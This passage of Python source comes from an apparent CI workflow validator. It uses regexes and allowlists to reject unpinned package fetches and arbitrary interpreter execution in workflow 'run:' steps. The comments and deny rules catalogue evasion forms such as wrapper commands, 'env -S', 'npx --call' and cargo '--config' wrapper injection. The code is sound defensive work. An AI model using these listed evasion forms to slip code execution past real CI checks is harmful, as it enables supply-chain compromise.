            # lookahead keeps `RUSTFLAGS=` and sentence-final `R.` unmatched.
            r"|(?:(?:x86_64|aarch64|arm64|i686|riscv64)(?:-[A-Za-z0-9_.]+)*-)?"
            r"R(?:-?[0-9]+(?:\.[0-9]+)*)?"
            r")"
            r"(?:\.(?:exe|cmd|bat|bin))?"
            r"(?![A-Za-z0-9_.:@-])"
        )
        extra_exec_runner_pats = (
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*(?:[A-Za-z0-9_.]+-)*javaw?c?(?:\.exe)?(?=\s|$)",
                "java/javac execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*cmake(?:\.exe)?\b[^\n;|&]*\s-(?:P|E)\b",
                "cmake -P/-E script execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*go(?:\.exe)?\s+run\b",
                "go run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*swift(?:\.exe)?(?=\s|$)",
                "swift execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*dotnet(?:\.exe)?\s+(?:run|script|exec|fsi)\b",
                "dotnet script/run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*zig(?:\.exe)?\s+run\b",
                "zig run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*crystal(?:\.exe)?\s+(?:run|eval)\b",
                "crystal run/eval execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*nim(?:\.exe)?\s+(?:r|e)\b",
                "nim r/e execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*nim(?:\.exe)?\b[^\n;|&]*\s(?:--run|-r)(?![A-Za-z0-9_-])",
                "nim compile --run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*gleam(?:\.exe)?\s+(?:run|shell)\b",
                "gleam run/shell execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*(?:cabal|stack)(?:\.exe)?\s+(?:run|repl|runghc|ghci)\b",
                "cabal/stack run/repl execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*lean(?:\.exe)?\b[^\n;|&]*\s--run\b",
                "lean --run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*odin(?:\.exe)?\s+run\b",
                "odin run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*v(?:\.exe)?\s+run\b",
                "v run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*(?:dmd|ldc2|gdc)(?:\.exe)?\b[^\n;|&]*\s-run\b",
                "dmd/ldc2/gdc -run execution",
            ),
            (
                r"(?<![A-Za-z0-9_./\\-])(?:[A-Za-z0-9_.+-]+/)*(?:nvim|vim|vi)(?:\.exe)?\b[^\n;|&]*\s(?:-l|-c|-S|--headless|-u\s*NONE)\b",
                "vim/nvim script execution",
            ),
        )
        for runner_pat, runner_label in extra_exec_runner_pats:
            if re.search(runner_pat, text):
                errors.append(
                    f"{rel}: interpreter invocation `{runner_label}` is not in the pinned allowlist "
                    "(inline interpreter execution / arbitrary code execution, INV-08)"
                )
        segment_delims = "\n;|&(){},"

        def interpreter_segment(start: int) -> str:
            seg_start = 0
            for j in range(start - 1, -1, -1):
                if text[j] in segment_delims:
                    seg_start = j + 1
                    break
            seg_end = len(text)
            for j in range(start, len(text)):
                if text[j] in segment_delims:
                    seg_end = j
                    break
            seg = text[seg_start:seg_end].strip()
            while True:
                prev = seg
                seg = re.sub(r"^(?:-\s+|>\s+|run\s*:\s*)", "", seg).strip()
                if seg == prev:
                    break
            return re.sub(r"\s+", " ", seg)

        for im in interp_token_re.finditer(text):
            if im.group(0) in allowed_hyphen_interp_tokens:
                continue
            segment = interpreter_segment(im.start())
            if segment in allowed_interp_cmds:
                continue
            # A composite action step key `shell: bash` is validated separately;
            # `shell: python` etc. is still rejected because python is matched here.
            errors.append(
                f"{rel}: interpreter invocation `{segment or im.group(0)}` is not in the pinned allowlist "
                "(inline interpreter execution / arbitrary code execution, INV-08)"
            )
        # `npx` may only invoke the lockfile-pinned `playwright` CLI; any other
        # package (or `--package`) is fetched remotely at run time (INV-08).
        for m in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*npx(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            npx_args = m.group(1).split()
            if any(
                a in ("-p", "--package") or a.startswith("--package=")
                for a in npx_args
            ):
                errors.append(
                    f"{rel}: npx --package is forbidden (unpinned remote package, INV-08); got `npx {m.group(1).strip()}`"
                )
                continue
            # Tokenize options before the package so a value option
            # (`--cache playwright some-pkg`) cannot make its value look
            # like the pinned package; unknown options fail closed.
            npx_opts_with_arg = {
                "--cache", "--prefix", "-w", "--workspace", "--registry",
                "--userconfig", "--globalconfig", "--loglevel", "--tag",
                "--otp", "--script-shell", "--node-options",
                "--install-strategy", "--save-prefix",
            }
            npx_flag_only = {
                "--no-install", "--ignore-existing", "-q", "--quiet",
                "--silent", "-s", "--verbose", "--offline",
                "--prefer-offline", "--foreground-scripts",
                "--ignore-scripts", "--no-audit", "--no-fund", "--yes",
                "-y", "--version", "-v", "--help", "-h",
            }
            pre_pkg_args = []
            pkg = None
            ni = 0
            while ni < len(npx_args):
                a = npx_args[ni]
                if not a.startswith("-"):
                    pkg = a
                    break
                pre_pkg_args.append(a)
                if "=" in a:
                    ni += 1
                    continue
                if a in npx_opts_with_arg:
                    ni += 2
                    continue
                if a in npx_flag_only or re.fullmatch(r"-[A-Za-z]*c[A-Za-z]*", a):
                    ni += 1
                    continue
                errors.append(
                    f"{rel}: npx option `{a}` is not in the pinned allowlist "
                    "(unknown npx options fail closed, INV-08)"
                )
                ni += 1
            if any(
                a in ("-c", "--call", "--shell-auto-fallback")
                or a.startswith("--call=")
                or re.fullmatch(r"-[A-Za-z]*c[A-Za-z]*", a)
                for a in pre_pkg_args
            ):
                errors.append(
                    f"{rel}: npx --call is forbidden (arbitrary shell execution, INV-08); got `npx {m.group(1).strip()}`"
                )
                continue
            if pkg is None or pkg != "playwright":
                errors.append(
                    f"{rel}: npx may only run the lockfile-pinned `playwright` CLI "
                    f"(got `npx {m.group(1).strip()}`)"
                )
        # `rustup` subcommands are tokenized (global flags may precede the
        # subcommand: `rustup --verbose default stable`) and allowlisted:
        # `default`/`update` only with an exact x.y.z toolchain, read-only
        # `show`/`which`/`toolchain list`/`component list`/`target list`,
        # and version/help flags. Component/target/self/toolchain installs
        # fetch from a moving channel and are forbidden (INV-08).
        for m in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*rustup(?:\.exe)?(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            toks = m.group(1).split()
            idx = 0
            while idx < len(toks) and toks[idx] in (
                "--verbose", "-v", "--quiet", "-q", "--help", "-h",
                "--version", "-V",
            ):
                idx += 1
            if idx >= len(toks):
                continue
            sub = toks[idx]
            rest_toks = toks[idx + 1:]
            positional = [t for t in rest_toks if not t.startswith("-")]
            if sub in ("default", "update"):
                channel = positional[0] if len(positional) == 1 else None
                if channel is None or not re.fullmatch(r"\d+\.\d+\.\d+", channel):
                    errors.append(
                        f"{rel}: `rustup {sub}` must pin an exact x.y.z toolchain version "
                        f"(moving channel is forbidden; got `rustup {sub}{' ' + ' '.join(rest_toks) if rest_toks else ''}`)"
                    )
            elif sub in ("show", "which"):
                continue
            elif sub in ("toolchain", "component", "target"):
                if positional[:1] != ["list"]:
                    errors.append(
                        f"{rel}: `rustup {sub} {' '.join(positional)}` is forbidden in workflows "
                        "(unpinned toolchain/component/target fetch, INV-08)"
                    )
            else:
                errors.append(
                    f"{rel}: `rustup {sub}` is not in the pinned allowlist "
                    "(only exact x.y.z default/update and read-only forms may run, INV-08)"
                )
        # JS package-manager subcommands are tokenized and ALLOWLISTED (a
        # denylist misses aliases like `npm isntall` and package-argument
        # installs like `pnpm i some-pkg`): global options placed before the
        # subcommand (`npm -g install`, `npm --audit-level moderate install`,
        # `pnpm --dir web add`) cannot hide what follows, unknown options
        # fail closed, and only lockfile installs (`npm ci` without package
        # arguments, `pnpm install --frozen-lockfile`, `yarn install
        # --immutable`), `run`/`test` scripts, read-only `list`, and
        # exact-version `yarn set version` / `pnpm env use|add` forms may
        # run (INV-08). `corepack <manager> ...` proxy forms are covered
        # because the manager token itself is matched.
        js_opts_with_arg = {
            "--dir", "--cwd", "--prefix", "--workspace", "--filter", "-C", "-w",
            "--registry", "--cache", "--userconfig", "--globalconfig",
            "--loglevel", "--tag", "--otp", "--audit-level", "--before",
            "--os", "--cpu", "--libc", "--store-dir", "--reporter", "--mutex",
            "--modules-folder", "--script-shell", "--node-options",
            "--lockfile-dir", "--virtual-store-dir", "--modules-dir",
            "--global-dir", "--state-dir", "--cache-dir", "--node-linker",
            "--package-import-method", "--install-directory", "-o",
            "--output", "--depth", "--install-strategy", "--save-prefix",
            "--engine-strict", "--fetch-retries", "--fetch-retry-factor",
            "--fetch-retry-mintimeout", "--fetch-retry-maxtimeout",
            "--fetch-timeout", "--https-proxy", "--proxy", "--cafile",
            "--cert", "--key", "--maxsockets", "--local-address",
            "--global-style", "--hoist-pattern", "--public-hoist-pattern",
            "--resolution-mode", "--child-concurrency", "--network-concurrency",
            "--side-effects-cache", "--use-node-version", "--global-bin-dir",
            "--global-pkg-dir", "--ignore-workspace-root-check",
        }
        js_flag_only_opts = {
            "-g", "--global", "--yes", "-y", "--silent", "-s", "--quiet",
            "-q", "--verbose", "-d", "--dev", "-D", "--save-dev", "-S",
            "--save", "-E", "--save-exact", "--frozen-lockfile",
            "--immutable", "--prefer-offline", "--offline",
            "--ignore-scripts", "--no-audit", "--no-fund", "--audit",
            "--fund", "--dry-run", "--json", "--production", "--prod", "-P",
            "--no-optional", "--optional", "--force", "-f", "--check-files",
            "--flat", "--ignore-engines", "--ignore-platform",
            "--ignore-optional", "--no-bin-links", "--no-lockfile",
            "--pure-lockfile", "--update-checksums",
            "--verify-store-integrity", "--strict-peer-dependencies",
            "--auto-install-peers", "--shamefully-hoist", "--hoist",
            "--version", "-v", "--help", "-h", "--activate", "--ignore-workspace",
            "--recursive", "-r", "--parallel", "--stream", "--aggregate-output",
            "--use-stderr", "--reporter-hide-prefix", "--long", "--parseable",
            "--global-style", "--legacy-peer-deps", "--strict-peer-deps",
            "--prefer-dedupe", "--dedupe", "--no-save", "--save-bundle",
            "--save-optional", "-O", "--save-peer", "--ignore-scripts",
        }

        def js_positional_and_flags(
            manager: str, toks: list[str]
        ) -> tuple[list[str], list[str]]:
            """Split manager argument tokens into positionals and flags,
            skipping known value options; unknown options fail closed."""
            positional: list[str] = []
            flags: list[str] = []
            idx = 0
            end_of_opts = False
            while idx < len(toks):
                tok = toks[idx]
                if not end_of_opts and tok == "--":
                    end_of_opts = True
                    idx += 1
                    continue
                if not end_of_opts and tok.startswith("-") and tok != "-":
                    flags.append(tok)
                    if "=" in tok:
                        idx += 1
                        continue
                    if tok in js_opts_with_arg:
                        idx += 2
                        continue
                    if tok in js_flag_only_opts or re.fullmatch(
                        r"-[A-Za-z]+", tok
                    ) and all(
                        f"-{ch}" in js_flag_only_opts for ch in tok[1:]
                    ):
                        idx += 1
                        continue
                    errors.append(
                        f"{rel}: `{manager}` option `{tok}` is not in the pinned allowlist "
                        "(unknown package-manager options fail closed, INV-08)"
                    )
                    idx += 1
                    continue
                positional.append(tok)
                idx += 1
            return positional, flags

        def js_exact_version(tok: str, *, allow_v: bool = False) -> bool:
            return bool(
                re.fullmatch(
                    r"(?:v)?\d+\.\d+\.\d+(?:\+[A-Za-z0-9.]+)?"
                    if allow_v
                    else r"\d+\.\d+\.\d+(?:\+[A-Za-z0-9.]+)?",
                    tok,
                )
            )

        for m in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*(npm|yarn|pnpm)(?:\.exe)?(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            manager, rest = m.group(1), m.group(2)
            toks = rest.split()
            # Global options before the subcommand, tokenized so a value
            # option (`--audit-level moderate`, `--store-dir <dir>`) cannot
            # be mistaken for the subcommand and hide what follows.
            idx = 0
            while idx < len(toks) and toks[idx].startswith("-") and toks[idx] != "-":
                tok = toks[idx]
                if "=" in tok:
                    idx += 1
                    continue
                if tok in js_opts_with_arg:
                    idx += 2
                    continue
                if tok in js_flag_only_opts or (
                    re.fullmatch(r"-[A-Za-z]+", tok)
                    and all(f"-{ch}" in js_flag_only_opts for ch in tok[1:])
                ):
                    idx += 1
                    continue
                errors.append(
                    f"{rel}: `{manager}` option `{tok}` is not in the pinned allowlist "
                    "(unknown package-manager options fail closed, INV-08)"
                )
                idx += 1
            if idx >= len(toks):
                continue
            sub = toks[idx]
            sub_toks = toks[idx + 1:]
            if manager == "npm" and sub == "ci":
                positional, _flags = js_positional_and_flags(manager, sub_toks)
                if positional:
                    errors.append(
                        f"{rel}: `npm ci` must not take package arguments "
                        f"(lockfile install only; got `npm ci {' '.join(positional)}`)"
                    )
            elif manager in ("pnpm", "yarn") and sub in ("install", "i"):
                positional, flags = js_positional_and_flags(manager, sub_toks)
                required = (
                    ("--frozen-lockfile",)
                    if manager == "pnpm"
                    else ("--immutable", "--frozen-lockfile")
                )
                if positional or not any(f in flags for f in required):
                    errors.append(
                        f"{rel}: `{manager} {sub}` must be a lockfile install without "
                        f"package arguments and with {' or '.join(required)} "
                        "(unpinned package fetch is forbidden, INV-08)"
                    )
            elif sub in ("run", "run-script", "test", "t", "list", "ls"):
                continue
            elif manager == "yarn" and sub == "set":
                positional, _flags = js_positional_and_flags(manager, sub_toks)
                if (
                    len(positional) != 2
                    or positional[0] != "version"
                    or not js_exact_version(positional[1])
                ):
                    errors.append(
                        f"{rel}: `yarn set version` must pin an exact x.y.z version "
                        f"(moving tag is forbidden; got `yarn set {' '.join(positional)}`)"
                    )
            elif manager == "yarn" and sub == "plugin":
                errors.append(
                    f"{rel}: `yarn plugin {' '.join(sub_toks)}` is forbidden in workflows "
                    "(unpinned plugin fetch, INV-08)"
                )
            elif manager == "pnpm" and sub == "env":
                positional, _flags = js_positional_and_flags(manager, sub_toks)
                if positional == ["list"]:
                    continue
                if (
                    len(positional) != 2
                    or positional[0] not in ("use", "add")
                    or not js_exact_version(positional[1], allow_v=True)
                ):
                    env_sub = positional[0] if positional else ""
                    errors.append(
                        f"{rel}: `pnpm env {env_sub}` must pin an exact x.y.z version "
                        f"(moving tag is forbidden; got `pnpm env {' '.join(positional)}`)"
                    )
            else:
                errors.append(
                    f"{rel}: `{manager} {sub}` is not in the pinned allowlist "
                    "(only lockfile install, run/test, and exact-version forms may run; "
                    "unpinned code fetch is forbidden, INV-08)"
                )
        # `corepack` is tokenized the same way (global options may precede
        # the subcommand) and allowlisted: `enable`/`disable`, exact-x.y.z
        # `prepare`/`use`/`install`/`pack` (EVERY spec token checked, so a
        # second moving spec cannot hide), or delegation to a manager whose
        # own allowlist above applies. `corepack up` (registry-latest
        # upgrade) and every other subcommand are forbidden (INV-08).
        for m in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*corepack(?:\.exe)?(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            toks = m.group(1).split()
            idx = 0
            while idx < len(toks) and toks[idx].startswith("-") and toks[idx] != "-":
                tok = toks[idx]
                if "=" in tok:
                    idx += 1
                    continue
                if tok in ("--install-directory", "-o", "--output"):
                    idx += 2
                    continue
                if tok in ("--help", "-h", "--version", "-v", "--activate",
                           "-g", "--global"):
                    idx += 1
                    continue
                errors.append(
                    f"{rel}: `corepack` option `{tok}` is not in the pinned allowlist "
                    "(unknown package-manager options fail closed, INV-08)"
                )
                idx += 1
            if idx >= len(toks):
                continue
            sub = toks[idx]
            sub_toks = toks[idx + 1:]
            if sub in ("npm", "pnpm", "yarn"):
                continue
            if sub in ("enable", "disable"):
                positional, _flags = js_positional_and_flags("corepack", sub_toks)
                if any("@" in tok for tok in positional):
                    errors.append(
                        f"{rel}: `corepack {sub}` must not take a version-tagged spec "
                        f"(moving tag is forbidden; got `corepack {sub} {' '.join(positional)}`)"
                    )
                continue
            if sub in ("prepare", "use", "install", "pack"):
                specs, _flags = js_positional_and_flags("corepack", sub_toks)
                if not specs or not all(
                    re.fullmatch(r"(?:yarn|pnpm|npm)@\d+\.\d+\.\d+(?:\+[A-Za-z0-9.]+)?", spec)
                    for spec in specs
                ):
                    errors.append(
                        f"{rel}: `corepack {sub}` must pin an exact x.y.z package-manager version "
                        f"(moving tag is forbidden; got `corepack {sub}{' ' + ' '.join(sub_toks) if sub_toks else ''}`)"
                    )
                continue
            errors.append(
                f"{rel}: `corepack {sub}` is not in the pinned allowlist "
                "(only enable/disable, exact x.y.z prepare/use/install/pack, and manager "
                "delegation may run, INV-08)"
            )
        # Lead-command allowlist for every `run:` shell segment (INV-08).
        # Enumerating interpreters/runners is whack-a-mole: any command that
        # is not in the reviewed set below is rejected as a segment lead,
        # whether it is a known interpreter (`chezscheme`, `sml`, `dart`),
        # an unknown tool, a path-qualified local script (`./evil.sh`), or
        # hidden behind a wrapper (`sudo`/`env`/`timeout`/`xargs`/...),
        # a pipe, a group/subshell, or control keywords (`if`/`then`/`do`).
        # Each allowed tool still has to pass its detailed pinning gate
        # above (apt `pkg=version`, cargo `--rev` SHA, corepack/yarn/pnpm
        # exact versions, docker digest, npx playwright, interpreter form).
        # Adding a new workflow tool therefore requires reviewing it here.
        allowed_lead_cmds = {
            "echo", "printf", "test", "[", "[[", "true", "false", ":", "cd",
            "set", "exit", "pwd", "mkdir", "rmdir", "cp", "mv", "rm", "ls",
            "cat", "sha256sum", "touch", "ln", "chmod", "basename", "dirname",
            "head", "tail", "wc", "grep", "sort", "uniq", "cut", "tr", "stat",
            "readlink", "realpath", "cmp", "diff", "tee",
            "git", "cargo", "rustup", "klaw-gov", "klaw-tools", "python3",
            "npm", "npx", "yarn", "pnpm", "corepack",
            "apt", "apt-get", "aptitude", "nala",
            "docker", "podman", "nerdctl",
        }
        allowed_lead_paths = {"/opt/klaw/sbin/klaw-deploy"}
        wrapper_opts_with_arg = {
            "sudo": {"-u", "-g", "-h", "-p", "-C", "-T", "-U"},
            "doas": {"-u", "-C"},
            "env": {"-u", "--unset", "-C", "--chdir"},
            "exec": {"-a"},
            "time": {"-o", "--output", "-f", "--format"},
            "timeout": {"-k", "--kill-after", "-s", "--signal"},
            "nice": {"-n", "--adjustment"},
            "stdbuf": {"-i", "--input", "-o", "--output", "-e", "--error"},
            "xargs": {"-I", "-i", "-n", "--max-args", "-P", "--max-procs",
                      "-d", "--delimiter", "-a", "--arg-file", "-E", "-e",
                      "--eof", "-s", "--max-chars", "-L", "--max-lines",
                      "--process-slot-var"},
            "ionice": {"-c", "--class", "-n", "--data", "-p", "--pid"},
            "taskset": {"-c", "--cpu-list", "-p", "--pid"},
            "chrt": {"-p", "--pid"},
            "flock": {"-w", "--timeout", "-E", "--conflict-exit-code"},
            "nsenter": {"-t", "--target", "-S", "--setuid", "-G", "--setgid",
                        "--wd"},
            "unshare": {"--map-user", "--map-group", "--setuid", "--setgid",
                        "--wd", "--mount-proc"},
            "strace": {"-e", "-o", "-p", "-s", "-u", "-E", "-a", "-b", "-I"},
            "ltrace": {"-e", "-o", "-p", "-s", "-u", "-l", "-x"},
        }
        wrapper_cmds = {
            "sudo", "doas", "env", "command", "builtin", "exec", "nohup",
            "setsid", "time", "timeout", "nice", "stdbuf", "xargs", "ionice",
            "taskset", "chrt", "flock", "unshare", "nsenter", "chroot",
            "strace", "ltrace",
        }
        # Wrappers whose first non-option token is not the command
        # (duration, lock file, chroot dir, cpu mask, priority).
        wrapper_drop_first_positional = {"timeout", "flock", "chroot", "taskset", "chrt"}

        def extract_run_shell_texts(src: str) -> list[str]:
            src_lines = src.splitlines()
            shells: list[str] = []
            i = 0
            while i < len(src_lines):
                line = src_lines[i]
                inline = re.match(r"^(\s*)(?:-\s+)?run\s*:\s*(.*)$", line)
                if inline and "{" not in line[: line.index("run")]:
                    key_col = line.index("run", len(inline.group(1)))
                    val = inline.group(2).strip()
                    if re.fullmatch(r"[|>][+-]?\d*", val):
                        block: list[str] = []
                        i += 1
                        content_indent: int | None = None
                        while i < len(src_lines):
                            ln = src_lines[i]
                            if not ln.strip():
                                block.append("")
                                i += 1
                                continue
                            ind = len(ln) - len(ln.lstrip())
                            if content_indent is None:
                                if ind <= key_col:
                                    break
                                content_indent = ind
                            if ind < content_indent:
                                break
                            block.append(ln[content_indent:])
                            i += 1
                        shells.append("\n".join(block))
                        continue
                    shell_lines = [val] if val else []
                    i += 1
                    # Plain/quoted scalar continuation (or a next-line scalar
                    # value): deeper-indented lines still belong to `run:`.
                    while i < len(src_lines):
                        ln = src_lines[i]
                        if not ln.strip():
                            break
                        ind = len(ln) - len(ln.lstrip())
                        if ind <= key_col:
                            break
                        shell_lines.append(ln.strip())
                        i += 1
                    shells.append("\n".join(shell_lines))
                    continue
                if "{" in line:
                    # Flow mapping (possibly multi-line): collect until the
                    # braces balance, then pull every `run:` value out.
                    joined = line
                    depth = joined.count("{") - joined.count("}")
                    while depth > 0 and i + 1 < len(src_lines):
                        i += 1
                        joined += " " + src_lines[i].strip()
                        depth += src_lines[i].count("{") - src_lines[i].count("}")
                    for fm in re.finditer(r"[{,]\s*run\s*:\s*", joined):
                        rest = joined[fm.end():]
                        fdepth = 0
                        cut = len(rest)
                        for j, ch in enumerate(rest):
                            if ch in "{[":
                                fdepth += 1
                            elif ch in "}]":
                                if fdepth == 0:
                                    cut = j
                                    break
                                fdepth -= 1
                            elif ch == "," and fdepth == 0:
                                cut = j
                                break
                        shells.append(rest[:cut])
                    i += 1
                    continue
                block_hdr = re.match(r"^(\s*)(?:-\s+)?.*:\s*[|>][+-]?\d*\s*$", line)
                if block_hdr:
                    # Non-`run:` block scalar (`path: |`, ...): its content
                    # is data, never scanned for `run:` keys.
                    hdr_col = len(block_hdr.group(1))
                    i += 1
                    content_indent = None
                    while i < len(src_lines):
                        ln = src_lines[i]
                        if not ln.strip():
                            i += 1
                            continue
                        ind = len(ln) - len(ln.lstrip())
                        if content_indent is None:
                            if ind <= hdr_col:
                                break
                            content_indent = ind
                        if ind < content_indent:
                            break
                        i += 1
                    continue
                i += 1
            return shells

        def shell_segments(shell: str) -> list[str]:
            # Drop heredoc bodies (data, not commands).
            kept: list[str] = []
            heredocs: list[str] = []
            for ln in shell.splitlines():
                if heredocs:
                    if ln.strip() == heredocs[0]:
                        heredocs.pop(0)
                    continue
                kept.append(ln)
                for hm in re.finditer(r"(?<!<)<<-?\s*([A-Za-z_][A-Za-z0-9_]*)", ln):
                    heredocs.append(hm.group(1))
            body = "\n".join(kept)
            body = re.sub(r"\$\{\{.*?\}\}", " GH_EXPR ", body, flags=re.DOTALL)
            # `[[ ... ]]` / `(( ... ))` are erased only in command position
            # on a single line; a literal `echo [[` argument must not erase
            # the following command lines (INV-08).
            body = re.sub(
                r"(?m)(^|[;|&]\s*|\b(?:if|elif|while|until|then|do)\s+|!\s+)\[\[[^\n]*?\]\]",
                r"\1 true ",
                body,
            )
            body = re.sub(
                r"(?m)(^|[;|&]\s*|\b(?:if|elif|while|until|then|do)\s+|!\s+)\(\([^\n]*?\)\)",
                r"\1 true ",
                body,
            )
            body = re.sub(r"\d*>&\d+|&>>?|>&\d+", " ", body)
            return re.split(r"\n|&&|\|\||[;|&()]", body)

        bad_leads: set[str] = set()

        def check_shell_segment(seg: str) -> None:
            toks = seg.split()
            while toks:
                tok = toks[0]
                if tok.startswith("#"):
                    return
                if tok in ("then", "do", "else", "{", "}", "!", "if", "elif",
                           "while", "until"):
                    toks = toks[1:]
                    continue
                if tok in ("for", "case", "select", "done", "fi", "esac"):
                    return
                if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", tok, flags=re.DOTALL):
                    toks = toks[1:]
                    continue
                if re.fullmatch(r"[&!][A-Za-z0-9_/-]+", tok):
                    # YAML anchor/tag on the `run:` value.
                    toks = toks[1:]
                    continue
                if re.fullmatch(r"\d*(?:>>?|<<<?|>&|<&)", tok):
                    toks = toks[2:]
                    continue
                if re.match(r"\d*(?:>>?|<<<?|>&|<&)\S", tok):
                    toks = toks[1:]
                    continue
                if tok in wrapper_cmds:
                    wrapper = tok
                    toks = toks[1:]
                    if wrapper == "env" and any(
                        t == "-S" or t.startswith("--split-string") for t in toks
                    ):
                        bad_leads.add("env -S")
                        return
                    if wrapper == "flock" and any(
                        t == "-c" or t.startswith("--command") for t in toks
                    ):
                        bad_leads.add("flock -c")
                        return
                    opts_with_arg = wrapper_opts_with_arg.get(wrapper, set())
                    while toks and toks[0].startswith("-") and toks[0] != "-":
                        opt = toks[0]
                        toks = toks[1:]
                        if opt == "--":
                            break
                        if opt in opts_with_arg and toks:
                            toks = toks[1:]
                    if wrapper == "env":
                        while toks and re.fullmatch(
                            r"[A-Za-z_][A-Za-z0-9_]*=.*", toks[0], flags=re.DOTALL
                        ):
                            toks = toks[1:]
                    if wrapper in wrapper_drop_first_positional and toks:
                        # `timeout 5 cmd`, `flock lock cmd`, `chroot dir cmd`,
                        # `taskset mask cmd`, `chrt prio cmd`; flag forms that
                        # already carry the value (`taskset -c 0 cmd`,
                        # `chrt -p pid`) leave the command in place, which
                        # the allowlist then judges directly.
                        if wrapper == "timeout" or not (
                            toks[0] in allowed_lead_cmds
                            or toks[0] in wrapper_cmds
                            or toks[0] in allowed_lead_paths
                        ):
                            toks = toks[1:]
                    if not toks:
                        if wrapper == "xargs":
                            return  # bare xargs runs echo
                        bad_leads.add(wrapper)
                        return
                    continue
                break
            if not toks:
                return
            lead = toks[0].strip("(){};")
            if not lead:
                return
            if lead in allowed_lead_cmds or lead in allowed_lead_paths:
                return
            if lead.startswith(("/bin/", "/usr/bin/")) and lead.rsplit("/", 1)[-1] in allowed_lead_cmds:
                return
            bad_leads.add(lead)

        for shell_text in extract_run_shell_texts(text):
            for segment in shell_segments(shell_text):
                check_shell_segment(segment)
        for lead in sorted(bad_leads):
            errors.append(
                f"{rel}: run command `{lead}` is not in the pinned allowlist "
                "(only reviewed workflow commands may run; unlisted interpreters/runners/tools "
                "are rejected regardless of invocation form, INV-08)"
            )

        # `cargo` is allowlisted to `--rev` SHA-pinned `cargo install
        # --locked` (plus version/help flags): `cargo run`/`script`/`build`
        # and every other subcommand execute or fetch outside the pinned
        # form, a `+stable`/`+nightly` toolchain selector is a moving
        # channel (only an exact `+x.y.z` selector may run), and an install
        # without `--locked` leaves dependency resolution unpinned.
        # --branch/--tag are moving references (INV-08).
        for m in re.finditer(r"(?<![A-Za-z0-9_@-])(?:[A-Za-z0-9_.+-]+/)*cargo(?:\.exe)?(?![A-Za-z0-9_@])([^\n;|&]*)", text):
            toks = m.group(1).split()
            idx = 0
            if idx < len(toks) and toks[idx].startswith("+"):
                selector = toks[idx][1:]
                if not re.fullmatch(r"\d+\.\d+\.\d+", selector):
                    errors.append(
                        f"{rel}: cargo toolchain selector `+{selector}` must pin an exact "
                        "x.y.z toolchain version (moving channel is forbidden, INV-08)"
                    )
                idx += 1
            while idx < len(toks) and toks[idx] in (
                "--verbose", "-v", "--quiet", "-q", "--help", "-h",
                "--version", "-V", "--frozen", "--locked", "--offline",
            ):
                idx += 1
            if idx >= len(toks):
                continue
            sub = toks[idx]
            args = " ".join(toks[idx + 1:])
            if sub != "install":
                errors.append(
                    f"{rel}: `cargo {sub}` is not in the pinned allowlist "
                    "(only --rev SHA-pinned `cargo install --locked` may run, INV-08)"
                )
                continue
            rev_m = re.search(r"--rev(?:=|\s+)(\S+)", args)
            if "--branch" in args or "--tag" in args or not rev_m or not (
                rev_m.group(1) == "${KLAW_LEAN4_REV}" or FULL_SHA_RE.fullmatch(rev_m.group(1))
            ):
                errors.append(
                    f"{rel}: every `cargo install` must pin --rev to a 40-char commit SHA "
                    f"(or ${{KLAW_LEAN4_REV}} in guide-pdf.yml); got `cargo install {args}`"
                )
            if "--locked" not in toks[idx + 1:]:
                errors.append(
                    f"{rel}: every `cargo install` must pass `--locked` "
                    f"(unpinned dependency resolution is forbidden, INV-08); got `cargo install {args}`"
                )
            # Install options are allowlisted too: `--config` can inject a
            # rustc-wrapper command and `--index`/`--registry` redirect the
            # fetch, so unknown options fail closed (INV-08).
            cargo_install_opts_with_arg = {
                "--git", "--rev", "--branch", "--tag", "--path", "--root",
                "--target", "--features", "-F", "--profile", "--bin",
                "--example", "--message-format", "--color", "--jobs", "-j",
                "--target-dir", "--version", "--list",
            }
            cargo_install_flag_only = {
                "--locked", "--frozen", "--offline", "--all-features",
                "--no-default-features", "--bins", "--examples", "--verbose",
                "-v", "--quiet", "-q", "--force", "-f", "--debug",
                "--timings", "--future-incompat-report",
            }
            ci = idx + 1
            while ci < len(toks):
                tok = toks[ci]
                if not tok.startswith("-"):
                    ci += 1
                    continue
                if "=" in tok:
                    opt_name = tok.split("=", 1)[0]
                    if opt_name not in cargo_install_opts_with_arg:
                        errors.append(
                            f"{rel}: `cargo install` option `{opt_name}` is not in the pinned allowlist "
                            "(config/registry injection is forbidden, INV-08)"
                        )
                    ci += 1
                    continue
                if tok in cargo_install_opts_with_arg:
                    ci += 2
